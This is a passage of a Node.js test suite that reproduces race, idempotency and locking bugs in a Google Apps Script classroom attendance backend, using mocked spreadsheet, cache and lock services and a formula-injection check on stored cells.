/**
 * Phase 2 (R3) RED Reproduction + Property-Based Fuzz Suite for Backend (code<X.Y.Z>.text).
 * Covers ALL 30 bug candidates (C1-01..C5-08) and ALL 9 invariants from teamwork_explorer_p2_1/handoff.md.
 *
 * Usage: node test-p2-fuzz-backend.js [path-to-backend.text]
 */
const assert = require('assert');
const crypto = require('crypto');
const fs = require('fs');
const path = require('path');
const vm = require('vm');

const ROOT = path.resolve(__dirname, '../../../..');

function newestBackend() {
  const files = fs.readdirSync(ROOT).filter(f => /^code\d+\.\d+\.\d+\.text$/.test(f));
  if (!files.length) throw new Error('No code<X.Y.Z>.text found in ' + ROOT);
  files.sort((a, b) => {
    const pa = a.match(/\d+/g).map(Number), pb = b.match(/\d+/g).map(Number);
    for (let i = 0; i < 3; i++) if (pa[i] !== pb[i]) return pa[i] - pb[i];
    return 0;
  });
  return path.join(ROOT, files[files.length - 1]);
}

const backendPath = process.argv[2] ? path.resolve(process.argv[2]) : newestBackend();
const backendSrc = fs.readFileSync(backendPath, 'utf8');

// Deterministic PRNG (Mulberry32)
function mulberry32(seed) {
  let a = seed >>> 0;
  return function () {
    a |= 0;
    a = (a + 0x6D2B79F5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

let passed = 0;
let failed = 0;
const results = [];

function check(id, name, fn) {
  try {
    fn();
    passed++;
    results.push({ id, name, ok: true });
    console.log('  PASS [' + id + '] ' + name);
  } catch (e) {
    failed++;
    const msg = String((e && e.message) || e).split('\n')[0];
    results.push({ id, name, ok: false, error: msg });
    console.log('  FAIL [' + id + '] ' + name + '\n       ' + msg);
  }
}

// Realistic Utilities.formatDate backed by Intl.DateTimeFormat
function gasFormatDate(d, tz, fmt) {
  const dt = (d && typeof d.getTime === 'function') ? d : new Date(d);
  if (isNaN(dt.getTime())) throw new Error('Invalid date');
  const zone = tz || 'Asia/Ho_Chi_Minh';
  const parts = {};
  new Intl.DateTimeFormat('en-US', {
    timeZone: zone,
    year: 'numeric',
    month: '2-digit',
    day: '2-digit',
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
    monthName: undefined,
    hourCycle: 'h23'
  }).formatToParts(dt).forEach(p => { parts[p.type] = p.value; });
  const monthsShort = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
  const monShort = monthsShort[Number(parts.month) - 1] || 'Jan';

  let offset = 'Z';
  try {
    const offStr = new Intl.DateTimeFormat('en-US', { timeZone: zone, timeZoneName: 'longOffset' })
      .formatToParts(dt).find(p => p.type === 'timeZoneName').value;
    const m = offStr.match(/GMT([+-]\d{2}:\d{2})/);
    if (m) offset = m[1];
    else if (offStr === 'GMT' || offStr === 'UTC') offset = '+00:00';
  } catch (e) {}

  if (fmt === 'yyyy') return parts.year;
  if (fmt === 'yyyy-MM-dd') return `${parts.year}-${parts.month}-${parts.day}`;
  if (fmt === 'HH:mm:ss') return `${parts.hour}:${parts.minute}:${parts.second}`;
  if (fmt === 'HH:mm') return `${parts.hour}:${parts.minute}`;
  if (fmt === 'dd/MM/yyyy') return `${parts.day}/${parts.month}/${parts.year}`;
  if (fmt === 'ddMMM') return `${parts.day}${monShort}`;
  if (fmt === 'ddMMM_HHmm') return `${parts.day}${monShort}_${parts.hour}${parts.minute}`;
  if (fmt === 'yyyyMMdd_HHmmss') return `${parts.year}${parts.month}${parts.day}_${parts.hour}${parts.minute}${parts.second}`;
  if (fmt === 'yyyy-MM-dd_HHmm') return `${parts.year}-${parts.month}-${parts.day}_${parts.hour}${parts.minute}`;
  if (fmt === "yyyy-MM-dd'T'HH:mm:ss") return `${parts.year}-${parts.month}-${parts.day}T${parts.hour}:${parts.minute}:${parts.second}`;
  if (fmt === "yyyy-MM-dd'T'HH:mm:ssXXX") return `${parts.year}-${parts.month}-${parts.day}T${parts.hour}:${parts.minute}:${parts.second}${offset}`;
  if (fmt === "yyyy-MM-dd'T'HH:mm:ssZ") return `${parts.year}-${parts.month}-${parts.day}T${parts.hour}:${parts.minute}:${parts.second}${offset.replace(':', '')}`;
  return `${parts.year}-${parts.month}-${parts.day}T${parts.hour}:${parts.minute}:${parts.second}${offset}`;
}

// Realistic FakeSheet that tracks @ numberFormat, simulates Sheets numeric coercion
// when format !== '@' (unless opt-out), and preserves custom backgrounds/fontColors/formulas.
class FakeSheet {
  constructor(name, rows, opts = {}) {
    this.name = name;
    this.v = (rows || []).map(r => r.slice());
    this.bg = {};
    this.fg = {};
    this.fmt = {};
    this.dispFmt = opts.dispFmt || {}; // e.g. 'r,c' -> fn(val)
    this.formulas = {};
    this.colFmt = {};
    this.hidden = false;
    this.coerceNumeric = opts.coerceNumeric !== false;
  }
  getName() { return this.name; }
  hideSheet() { this.hidden = true; return this; }
  setFrozenRows() { return this; }
  setFrozenColumns() { return this; }
  autoResizeColumns() { return this; }
  setTabColor() { return this; }
  setColumnWidth() { return this; }
  getLastRow() {
    let n = this.v.length;
    while (n > 0 && this.v[n - 1].every(x => x === '' || x === undefined || x === null)) n--;
    return n;
  }
  getLastColumn() { return this.v.reduce((m, r) => Math.max(m, r.length), 0); }
  _hasTextFmt(r, c) {
    return this.fmt[r + ',' + c] === '@' || this.colFmt[c] === '@';
  }
  _coerceCell(r, c, val) {
    if (typeof val !== 'string') return val;
    if (this._hasTextFmt(r, c)) return val;
    if (this.coerceNumeric && /^0\d+$/.test(val)) return Number(val);
    return val;
  }
  _set(r, c, val) {
    while (this.v.length < r) this.v.push([]);
    const row = this.v[r - 1];
    while (row.length < c - 1) row.push('');
    row[c - 1] = this._coerceCell(r, c, val);
  }
  _get(r, c) {
    const x = (this.v[r - 1] || [])[c - 1];
    return x === undefined ? '' : x;
  }
  _disp(r, c) {
    const v = this._get(r, c);
    const key = r + ',' + c;
    if (this.dispFmt[key]) return String(this.dispFmt[key](v));
    return String(v === undefined || v === null ? '' : v);
  }
  appendRow(r) {
    const rowIdx = this.getLastRow() + 1;
    r.forEach((val, idx) => this._set(rowIdx, idx + 1, val));
  }
  deleteRow(r) {
    if (r >= 1 && r <= this.v.length) this.v.splice(r - 1, 1);
  }
  getDataRange() {
    return this.getRange(1, 1, Math.max(1, this.getLastRow()), Math.max(1, this.getLastColumn()));
  }
  getRange(r, c, nr, nc) {
    const sh = this;
    if (typeof r === 'string') {
      const mCol = r.match(/^([A-Z]+):([A-Z]+)$/);
      const mCell = r.match(/^([A-Z]+)(\d+)$/);
      const colNum = s => s.split('').reduce((a, ch) => a * 26 + (ch.charCodeAt(0) - 64), 0);
      const rgA1 = {
        setNumberFormat(f) {
          if (mCol) {
            for (let cc = colNum(mCol[1]); cc <= colNum(mCol[2]); cc++) sh.colFmt[cc] = f;
          } else if (mCell) {
            sh.fmt[Number(mCell[2]) + ',' + colNum(mCell[1])] = f;
          }
          return rgA1;
        },
        setValue(val) {
          if (mCell) sh._set(Number(mCell[2]), colNum(mCell[1]), val);
          return rgA1;
        },
        getValue() { return mCell ? sh._get(Number(mCell[2]), colNum(mCell[1])) : ''; },
        setFormula(f) {
          if (mCell) {
            sh.formulas[Number(mCell[2]) + ',' + colNum(mCell[1])] = f;
            sh._set(Number(mCell[2]), colNum(mCell[1]), f);
          }
          return rgA1;
        },
        getFormula() { return mCell ? (sh.formulas[Number(mCell[2]) + ',' + colNum(mCell[1])] || '') : ''; },
        clearContent() { if (mCell) sh._set(Number(mCell[2]), colNum(mCell[1]), ''); return rgA1; },
        setFontColor() { return rgA1; },
        setFontWeight() { return rgA1; }
      };
      return rgA1;
    }
    nr = nr === undefined ? 1 : nr;
    nc = nc === undefined ? 1 : nc;
    const grid = fn => {
      const out = [];
      for (let i = 0; i < nr; i++) {
        const line = [];
        for (let j = 0; j < nc; j++) line.push(fn(r + i, c + j));
        out.push(line);
      }
      return out;
    };
    const rg = {
      getValues: () => grid((a, b) => sh._get(a, b)),
      getDisplayValues: () => grid((a, b) => sh._disp(a, b)),
      getValue: () => sh._get(r, c),
      getBackgrounds: () => grid((a, b) => sh.bg[a + ',' + b] || '#ffffff'),
      getFontColors: () => grid((a, b) => sh.fg[a + ',' + b] || '#000000'),
      setValues: vals => {
        vals.forEach((line, i) => line.forEach((x, j) => sh._set(r + i, c + j, x)));
        return rg;
      },
      setValue: val => {
        for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) sh._set(r + i, c + j, val);
        return rg;
      },
      setNumberFormat: f => {
        for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) {
          sh.fmt[(r + i) + ',' + (c + j)] = f;
          if (nr >= 1 && r <= 2 && c > 0) sh.colFmt[c + j] = sh.colFmt[c + j] || f;
        }
        return rg;
      },
      setBackground: x => {
        for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) sh.bg[(r + i) + ',' + (c + j)] = x || '#ffffff';
        return rg;
      },
      setFontColor: x => {
        for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) sh.fg[(r + i) + ',' + (c + j)] = x || '#000000';
        return rg;
      },
      setFontWeight: () => rg,
      clearContent: () => {
        for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) sh._set(r + i, c + j, '');
        return rg;
      },
      clearFormat: () => {
        for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) {
          delete sh.fmt[(r + i) + ',' + (c + j)];
          delete sh.bg[(r + i) + ',' + (c + j)];
        }
        return rg;
      }
    };
    return rg;
  }
}

const CLASS_LAT = 10.8;
const CLASS_LNG = 106.6;

function buildEnv(opts = {}) {
  const nowStart = opts.nowMs || Date.parse('2026-11-26T08:00:00+07:00');
  const cacheStore = Object.assign({}, opts.cache || {});
  const propStore = Object.assign({
    QR_TIMEZONE: opts.qrTimeZone || 'Asia/Ho_Chi_Minh',
    TEACHER_MASTER_KEY: 'TKEY_P2_MASTER_SECRET_KEY',
    INSTALLATION_ID: 'INST_P2'
  }, opts.props || {});

  const cache = {
    get: k => (k in cacheStore ? cacheStore[k] : null),
    put: (k, v) => { cacheStore[k] = String(v); },
    remove: k => { delete cacheStore[k]; },
    removeAll: ks => (ks || []).forEach(k => delete cacheStore[k])
  };
  const propsApi = {
    getProperty: k => (k in propStore ? propStore[k] : null),
    setProperty: (k, v) => { propStore[k] = String(v); },
    deleteProperty: k => { delete propStore[k]; },
    getKeys: () => Object.keys(propStore)
  };

  const lockState = { held: false, tries: 0, releases: 0, onRelease: null };
  const lockApi = {
    getScriptLock: () => ({
      tryLock: () => { lockState.tries++; lockState.held = true; return true; },
      waitLock: () => { lockState.tries++; lockState.held = true; },
      releaseLock: () => {
        lockState.held = false;
        lockState.releases++;
        if (lockState.onRelease) lockState.onRelease();
      }
    })
  };

  const dashRows = opts.dashRows || [
    ['Setting', 'Value'],
    ['Lecturer', 'Prof. Test'],
    ['Install_ID', 'INST_P2'],
    ['API_URL', 'https://script.google.com/macros/s/AKfycbyTEST/exec'],
    ['Frontend_URL', 'https://tntrung8321.github.io/ccs'],
    ['Status', ''],
    ['', ''],
    ['', ''],
    ['QR', '', '']
  ];
  const classRows = opts.classRows || [
    ['Class_ID', 'Class_Name', 'Active_QR_Secret', 'Room_Lat', 'Room_Lng', 'Radius_Meters', 'Present_Mins', 'Late_Mins', 'Registration_Open'],
    ['C1', 'Class 1', 'QR_C1_SECRET', CLASS_LAT, CLASS_LNG, 100, 3, 15, 'YES']
  ];
  const rosterRows = opts.rosterRows || [
    ['No.', 'Student_ID', 'Full_Name', 'Total_Present', 'Total_Late'],
    [1, '12345678', 'Nguyen Van A', 0, 0]
  ];
  const deviceRows = opts.deviceRows || [
    ['Student_ID', 'Canonical_Name', 'Credential_Verifier', 'Registered_At', 'Status', 'Reset_Count', 'Last_Reset_At']
  ];
  const sessionRows = opts.sessionRows || [
    ['Session_ID', 'Class_ID', 'Session_Label', 'Opened_At', 'Present_Until', 'Closes_At', 'Closed_Manually_At', 'Room_Lat', 'Room_Lng', 'Radius_m', 'QR_Mode']
  ];
  const attendRows = opts.attendRows || [
    ['Attendance_ID', 'Request_ID', 'Session_ID', 'Class_ID', 'Student_ID', 'Status', 'Recorded_At', 'Distance_m', 'Accuracy_m', 'Source']
  ];
  const auditRows = opts.auditRows || [
    ['Timestamp', 'Actor', 'Action', 'Target', 'Details']
  ];

  const sheets = [
    new FakeSheet('Setup_&_Dashboard', dashRows, { coerceNumeric: false }),
    new FakeSheet('Classes_Config', classRows),
    new FakeSheet('Device_Registry', deviceRows),
    new FakeSheet('Sessions_Log', sessionRows),
    new FakeSheet('Attendance_Log', attendRows),
    new FakeSheet('Audit_Log', auditRows),
    new FakeSheet('C1', rosterRows)
  ];
  // Match ensureDevicesTab ('A:A') and ensureAttendanceTab ('E:E') and createFormattedRosterTab ('B:B') unless disabled
  if (!opts.skipDefaultTextFormats) {
    sheets.find(s => s.name === 'Device_Registry').getRange('A:A').setNumberFormat('@');
    sheets.find(s => s.name === 'Attendance_Log').getRange('E:E').setNumberFormat('@');
    sheets.find(s => s.name === 'C1').getRange('B:B').setNumberFormat('@');
  }
  if (opts.extraSheets) opts.extraSheets.forEach(s => sheets.push(s));

  const ss = {
    getId: () => 'SS_P2',
    getName: () => opts.ssName || 'Master Sheet',
    getSheets: () => sheets.slice(),
    getSheetByName: n => sheets.find(s => s.name === n) || null,
    insertSheet: n => { const s = new FakeSheet(n, []); sheets.push(s); return s; },
    deleteSheet: sh => { const idx = sheets.indexOf(sh); if (idx >= 0) sheets.splice(idx, 1); }
  };

  const prompts = (opts.prompts || []).slice();
  const alerts = [];
  const ui = {
    ButtonSet: { OK_CANCEL: 'OK_CANCEL', YES_NO: 'YES_NO', OK: 'OK' },
    Button: { OK: 'OK', YES: 'YES', NO: 'NO', CANCEL: 'CANCEL' },
    prompt: () => {
      const nxt = prompts.shift() || { button: 'OK', text: '' };
      return { getSelectedButton: () => nxt.button || 'OK', getResponseText: () => nxt.text || '' };
    },
    alert: (t, m) => { alerts.push([t, m]); return opts.alertAnswer || 'YES'; },
    showModalDialog: () => {}
  };

  const ctx = vm.createContext({
    console, Math, Number, String, JSON, Array, Object, Boolean, Set, Map, Error, RegExp, isFinite, isNaN, parseInt, parseFloat, encodeURIComponent, decodeURIComponent,
    CacheService: { getScriptCache: () => cache },
    PropertiesService: { getScriptProperties: () => propsApi },
    LockService: lockApi,
    SpreadsheetApp: {
      flush: () => {},
      getActiveSpreadsheet: () => ss,
      getUi: () => ui
    },
    DriveApp: {
      getFileById: () => ({ makeCopy: () => ({ getId: () => 'BACKUP_P2_1' }) })
    },
    CalendarApp: {
      getDefaultCalendar: () => ({ getEventsForDay: () => [] })
    },
    HtmlService: {
      createHtmlOutput: h => ({ html: h, setWidth() { return this; }, setHeight() { return this; } })
    },
    Session: {
      getScriptTimeZone: () => opts.scriptTimeZone || 'UTC'
    },
    Utilities: {
      formatDate: gasFormatDate,
      base64EncodeWebSafe: s => Buffer.from(String(s), 'utf8').toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, ''),
      computeDigest: (_alg, s) => Array.from(crypto.createHash('sha256').update(String(s), 'utf8').digest()).map(b => (b > 127 ? b - 256 : b)),
      DigestAlgorithm: { SHA_256: 'SHA_256' },
      Charset: { UTF_8: 'UTF_8' },
      getUuid: () => 'uuid-p2',
      sleep: () => {}
    }
  });

  ctx.__NOW = nowStart;
  vm.runInContext(`(function(){ const RD = Date; class FD extends RD { constructor(...a) { if (a.length === 0) super(globalThis.__NOW); else super(...a); } static now() { return globalThis.__NOW; } } globalThis.Date = FD; })();`, ctx);
  vm.runInContext(backendSrc, ctx);
  vm.runInContext(`jsonResponse = o => o;`, ctx);

  return { ctx, ss, cacheStore, propStore, lockState, alerts, setNow: ms => { ctx.__NOW = ms; } };
}

const FORMULA_TRIGGER_RE = /^[\s\u00A0]*[=+\-@\t\r]/;
function assertNoFormulaInjection(sheet, sheetName, skipCellFn) {
  const rows = sheet.v;
  for (let r = 0; r < rows.length; r++) {
    for (let c = 0; c < rows[r].length; c++) {
      if (skipCellFn && skipCellFn(r + 1, c + 1, rows[r][c])) continue;
      const val = rows[r][c];
      if (typeof val === 'string' && FORMULA_TRIGGER_RE.test(val)) {
        // Allow plain '-' attendance status marker in class grid/logs
        if (val.trim() === '-') continue;
        assert.fail(`Formula injection vector stored raw at ${sheetName}!R${r + 1}C${c + 1}: ${JSON.stringify(val)}`);
      }
    }
  }
}

console.log('=== Phase 2 RED Fuzz & Repro Suite: Backend (' + path.basename(backendPath) + ') ===');

// ---------------- CATEGORY 1: RACE / IDEMPOTENCY / LOCK BOUNDARIES ----------------

check('C1-01', 'TEACHER_MANUAL_MARK idempotent on same requestId & stores caller requestId', () => {
  const env = buildEnv();
  const cred = 'CRED_1234567890123456';
  env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_OPEN' });
  const r1 = env.ctx.handleTeacherManualMark(env.ss, { classId: 'C1', studentId: '12345678', status: 'P', requestId: 'RQ_M1' });
  assert.strictEqual(r1.ok, true);
  const attAfter1 = env.ss.getSheetByName('Attendance_Log').v;
  assert.strictEqual(attAfter1[1][1], 'RQ_M1', 'Attendance_Log col B should store caller requestId, got ' + attAfter1[1][1]);

  // Simulate another legitimate edit changing status to 'L' in sheet, then retry of RQ_M1 arriving late
  env.ss.getSheetByName('Attendance_Log')._set(2, 6, 'L');
  env.ctx.invalidateClassCache('C1');
  const auditsBefore = env.ss.getSheetByName('Audit_Log').v.length;
  env.ctx.handleTeacherManualMark(env.ss, { classId: 'C1', studentId: '12345678', status: 'P', requestId: 'RQ_M1' });
  assert.strictEqual(env.ss.getSheetByName('Audit_Log').v.length, auditsBefore, 'retry with same requestId must not re-execute');
  assert.strictEqual(env.ss.getSheetByName('Attendance_Log').v[1][5], 'L', 'retry must not overwrite newer mark');
});

check('C1-02', 'TEACHER_RESET_DEVICE retry with same requestId does NOT revoke freshly bound device', () => {
  const credOld = 'OLD_CREDENTIAL_123456789';
  const credNew = 'NEW_CREDENTIAL_987654321';
  const env = buildEnv({
    deviceRows: [
      ['Student_ID', 'Canonical_Name', 'Credential_Verifier', 'Registered_At', 'Status', 'Reset_Count', 'Last_Reset_At'],
      ['12345678', 'Nguyen Van A', crypto.createHash('sha256').update(credOld).digest('hex'), '2026-11-20T08:00:00+07:00', 'ACTIVE', 0, '']
    ]
  });
  const newHash = env.ctx.sha256Hex(credNew);
  env.cacheStore['DEV_PEND_12345678'] = JSON.stringify({
    hash: newHash, firstMs: env.ctx.__NOW, lat: CLASS_LAT, lng: CLASS_LNG, classId: 'C1', sessionId: 'SES_1', uaLabel: 'CHROME', hashes: [newHash], multi: false, fpMatch: ''
  });
  env.cacheStore['PEND_H_' + newHash] = '12345678';

  const r1 = env.ctx.handleTeacherResetDevice(env.ss, { studentId: '12345678', requestId: 'RQ_RST1' });
  assert.strictEqual(r1.ok, true);
  assert.strictEqual(r1.boundPending, true);

  const r2 = env.ctx.handleTeacherResetDevice(env.ss, { studentId: '12345678', requestId: 'RQ_RST1' });
  assert.strictEqual(r2.ok, true);
  const devRow = env.ss.getSheetByName('Device_Registry').v[1];
  assert.strictEqual(devRow[4], 'ACTIVE', 'Retry must NOT revoke freshly bound device (got ' + devRow[4] + ')');
  assert.strictEqual(devRow[5], 1, 'Reset_Count must remain 1 on retry (got ' + devRow[5] + ')');
});

check('C1-03', 'TEACHER_TOGGLE_REG retry with same requestId toggles only once', () => {
  const env = buildEnv();
  env.ctx.handleTeacherToggleReg(env.ss, { classId: 'C1', requestId: 'RQ_REG1' });
  assert.strictEqual(env.ss.getSheetByName('Classes_Config').v[1][8], 'NO');
  env.ctx.handleTeacherToggleReg(env.ss, { classId: 'C1', requestId: 'RQ_REG1' });
  assert.strictEqual(env.ss.getSheetByName('Classes_Config').v[1][8], 'NO', 'Retry flipped Registration_Open back to YES');
});

check('C1-04', 'TEACHER_ROTATE_STATIC_QR uses LockService and deduplicates by requestId', () => {
  const env = buildEnv();
  const triesBefore = env.lockState.tries;
  env.ctx.handleTeacherRotateStaticQr(env.ss, { classId: 'C1', requestId: 'RQ_ROT1' });
  assert.ok(env.lockState.tries > triesBefore, 'TEACHER_ROTATE_STATIC_QR must acquire LockService');
  const sec1 = env.ss.getSheetByName('Classes_Config').v[1][2];
  env.ctx.handleTeacherRotateStaticQr(env.ss, { classId: 'C1', requestId: 'RQ_ROT1' });
  const sec2 = env.ss.getSheetByName('Classes_Config').v[1][2];
  assert.strictEqual(sec2, sec1, 'Retry with same requestId rotated QR secret a second time');
});

check('C1-05', 'rebuildSingleClassGrid acquires and holds LockService internally during Attendance_Log read & roster write', () => {
  const env = buildEnv();
  env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_1' });
  let inRebuild = false;
  let rebuildCalled = false;
  let lockHeldAtEntry = null;
  let lockHeldDuringAttRead = null;
  let lockHeldDuringRosterWrite = null;
  const attSheet = env.ss.getSheetByName('Attendance_Log');
  const origAttGetRange = attSheet.getRange.bind(attSheet);
  attSheet.getRange = function () {
    const rg = origAttGetRange.apply(this, arguments);
    if (inRebuild) {
      const origGetValues = rg.getValues;
      rg.getValues = function () {
        lockHeldDuringAttRead = env.lockState.held;
        return origGetValues.apply(this, arguments);
      };
    }
    return rg;
  };
  const c1Sheet = env.ss.getSheetByName('C1');
  const origC1GetRange = c1Sheet.getRange.bind(c1Sheet);
  c1Sheet.getRange = function () {
    const rg = origC1GetRange.apply(this, arguments);
    if (inRebuild) {
      const origSetValues = rg.setValues;
      rg.setValues = function () {
        lockHeldDuringRosterWrite = env.lockState.held;
        return origSetValues.apply(this, arguments);
      };
    }
    return rg;
  };
  vm.runInContext(`
    (function(){
      const orig = rebuildSingleClassGrid;
      rebuildSingleClassGrid = function(ss, cid) {
        __probeRebuildEnter();
        try { return orig.apply(this, arguments); }
        finally { __probeRebuildExit(); }
      };
    })();
  `, env.ctx);
  env.ctx.__probeRebuildEnter = () => { rebuildCalled = true; inRebuild = true; lockHeldAtEntry = env.lockState.held; };
  env.ctx.__probeRebuildExit = () => { inRebuild = false; };
  env.ctx.handleTeacherManualMark(env.ss, { classId: 'C1', studentId: '12345678', status: 'P', requestId: 'M_LOCK' });
  assert.strictEqual(rebuildCalled, true, 'rebuildSingleClassGrid was not called');
  assert.strictEqual(lockHeldAtEntry, false, 'runDeferredTeacherState_ must release outer lock before rebuild (M4)');
  assert.strictEqual(lockHeldDuringAttRead, true, 'rebuildSingleClassGrid read Attendance_Log without LockService (lockHeld=' + lockHeldDuringAttRead + ')');
  assert.strictEqual(lockHeldDuringRosterWrite, true, 'rebuildSingleClassGrid wrote roster without LockService (lockHeld=' + lockHeldDuringRosterWrite + ')');
  assert.strictEqual(env.lockState.held, false, 'rebuildSingleClassGrid left LockService held after completion');
});

check('C1-06', 'isTeacherReqDone_ scopes cache key by action/subAction/classId (no cross-action collision)', () => {
  const env = buildEnv();
  env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'SHARED_REQ_1' });
  assert.strictEqual(env.ctx.getLatestOpenSession(env.ss, 'C1') !== null, true);
  env.ctx.handleTeacherControlSession(env.ss, { classId: 'C1', subAction: 'CLOSE_NOW', requestId: 'SHARED_REQ_1' });
  assert.strictEqual(env.ctx.getLatestOpenSession(env.ss, 'C1'), null, 'CLOSE_NOW was skipped because START_SESSION used the same requestId');
});

check('C1-07', 'writeManualMarksForDay_ past HIST row never shadows today open session in getAllLatestSessionsMap or controls', () => {
  const env = buildEnv();
  env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_TODAY' });
  const todaySes = env.ctx.getLatestOpenSession(env.ss, 'C1');
  assert.ok(todaySes && todaySes.isOpen);

  // Append historical manual mark row at bottom of Sessions_Log
  const wr = env.ctx.writeManualMarksForDay_(env.ss, 'C1', '2026-11-10', { '12345678': 'P' }, { actor: 'SYNC2W' });
  assert.strictEqual(wr.ok, true);

  const latest = env.ctx.getAllLatestSessionsMap(env.ss, true).C1;
  assert.strictEqual(latest.isOpen, true, 'Past HIST row shadowed today open session in getAllLatestSessionsMap');
  assert.strictEqual(latest.sessionId, todaySes.sessionId);

  const ctrl = env.ctx.handleTeacherControlSession(env.ss, { classId: 'C1', subAction: 'CLOSE_NOW', requestId: 'CLOSE_TODAY' });
  assert.strictEqual(ctrl.ok, true, 'CLOSE_NOW failed with ' + JSON.stringify(ctrl));
  assert.strictEqual(env.ctx.getLatestOpenSession(env.ss, 'C1'), null, 'Today session should now be closed');
});

check('C1-08', 'handleStudentCheckIn prevents duplicate Attendance_Log row even when SES_ATT_MAP_V36_ cache is stale', () => {
  const cred = 'CRED_STUDENT_1234567890';
  const env = buildEnv();
  env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_1' });
  const r1 = env.ctx.handleStudentCheckIn(env.ss, {
    studentId: '12345678', classId: 'C1', credential: cred, requestId: 'REQ_1',
    lat: CLASS_LAT, lng: CLASS_LNG, accuracy: 10
  }, env.ctx.__NOW);
  assert.strictEqual(r1.ok, true);

  // Simulate lock-free handleTeacherGetState overwriting SES_ATT_MAP_V36_ with stale empty snapshot & eviction of SES_ATT_
  const sesId = r1.receipt.sessionId;
  env.cacheStore['SES_ATT_MAP_V36_' + sesId] = JSON.stringify({});
  delete env.cacheStore['SES_ATT_' + sesId + '_12345678'];
  delete env.cacheStore['REQ_REC_REQ_1'];

  // Advance clock by 5s so spamKey expired, retry with new requestId
  env.setNow(env.ctx.__NOW + 5000);
  const r2 = env.ctx.handleStudentCheckIn(env.ss, {
    studentId: '12345678', classId: 'C1', credential: cred, requestId: 'REQ_2',
    lat: CLASS_LAT, lng: CLASS_LNG, accuracy: 10
  }, env.ctx.__NOW);
  assert.strictEqual(r2.code, 'ALREADY_RECORDED', 'Expected ALREADY_RECORDED, got ' + r2.code);
  const rowsForStu = env.ss.getSheetByName('Attendance_Log').v.slice(1).filter(r => r[2] === sesId && r[4] === '12345678');
  assert.strictEqual(rowsForStu.length, 1, 'Duplicate Attendance_Log row inserted due to stale SES_ATT_MAP_V36_');

  // Also verify findExistingAttendance does not alias empty stored requestId to caller requestId
  env.ss.getSheetByName('Attendance_Log')._set(2, 2, '');
  env.ctx.getSessionAttendanceMap(env.ss, sesId, true);
  const found = env.ctx.findExistingAttendance(env.ss, sesId, '12345678', 'CALLER_FAKE_REQ');
  assert.notStrictEqual(found.requestId, 'CALLER_FAKE_REQ', 'findExistingAttendance aliased empty requestId to caller requestId');
});

check('C1-09', 'handleStudentCheckIn canUpgradeLate updates existing L row in-place instead of appending duplicate row', () => {
  const cred = 'CRED_UPGRADE_LATE_123456';
  const env = buildEnv();
  env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_UPG' });
  // Move past Present_Mins (3m) into Late window (+5m)
  env.setNow(env.ctx.__NOW + 5 * 60 * 1000);
  const r1 = env.ctx.handleStudentCheckIn(env.ss, {
    studentId: '12345678', classId: 'C1', credential: cred, requestId: 'REQ_LATE',
    lat: CLASS_LAT, lng: CLASS_LNG, accuracy: 10
  }, env.ctx.__NOW);
  assert.strictEqual(r1.receipt.status, 'L');
  const sesId = r1.receipt.sessionId;

  // Lecturer extends Present window by 2m
  env.ctx.handleTeacherControlSession(env.ss, { classId: 'C1', subAction: 'EXTEND_2M', requestId: 'EXT_1' });
  env.setNow(env.ctx.__NOW + 5000);
  const r2 = env.ctx.handleStudentCheckIn(env.ss, {
    studentId: '12345678', classId: 'C1', credential: cred, requestId: 'REQ_UPG_P',
    lat: CLASS_LAT, lng: CLASS_LNG, accuracy: 10
  }, env.ctx.__NOW);
  assert.strictEqual(r2.receipt.status, 'P');
  const rows = env.ss.getSheetByName('Attendance_Log').v.slice(1).filter(r => r[2] === sesId && r[4] === '12345678');
  assert.strictEqual(rows.length, 1, 'canUpgradeLate appended a duplicate row instead of updating existing row (count=' + rows.length + ')');
  assert.strictEqual(rows[0][5], 'P');
});

check('C1-10', 'DEV_PEND_ commit executes inside LockService (not after releaseLock)', () => {
  const env = buildEnv({
    deviceRows: [
      ['Student_ID', 'Canonical_Name', 'Credential_Verifier', 'Registered_At', 'Status', 'Reset_Count', 'Last_Reset_At'],
      ['12345678', 'Nguyen Van A', crypto.createHash('sha256').update('OLD_CRED_1234567890').digest('hex'), '2026-11-20T08:00:00+07:00', 'ACTIVE', 0, '']
    ]
  });
  env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_PEND' });
  let pendPresentAtRelease = null;
  env.lockState.onRelease = () => {
    if ('DEV_PEND_12345678' in env.cacheStore) pendPresentAtRelease = true;
    else if (pendPresentAtRelease === null) pendPresentAtRelease = false;
  };
  const r = env.ctx.handleStudentCheckIn(env.ss, {
    studentId: '12345678', classId: 'C1', credential: 'FOREIGN_CRED_123456789', requestId: 'REQ_MM',
    lat: CLASS_LAT, lng: CLASS_LNG, accuracy: 10
  }, env.ctx.__NOW);
  assert.strictEqual(r.code, 'ERR_CREDENTIAL_MISMATCH');
  assert.strictEqual(pendPresentAtRelease, true, 'DEV_PEND_ was committed after lock.releaseLock()');
});

check('C1-11', 'CANCEL_MISTAKEN_SESSION clears DEV_OK_, SES_ATT_, REQ_REC_ so student is not blocked by OLD_DEVICE_USED', () => {
  const cred1 = 'CRED_PHONE1_1234567890';
  const cred2 = 'CRED_PHONE2_0987654321';
  const env = buildEnv();
  env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_MIST' });
  const r1 = env.ctx.handleStudentCheckIn(env.ss, {
    studentId: '12345678', classId: 'C1', credential: cred1, requestId: 'REQ_MIST_1',
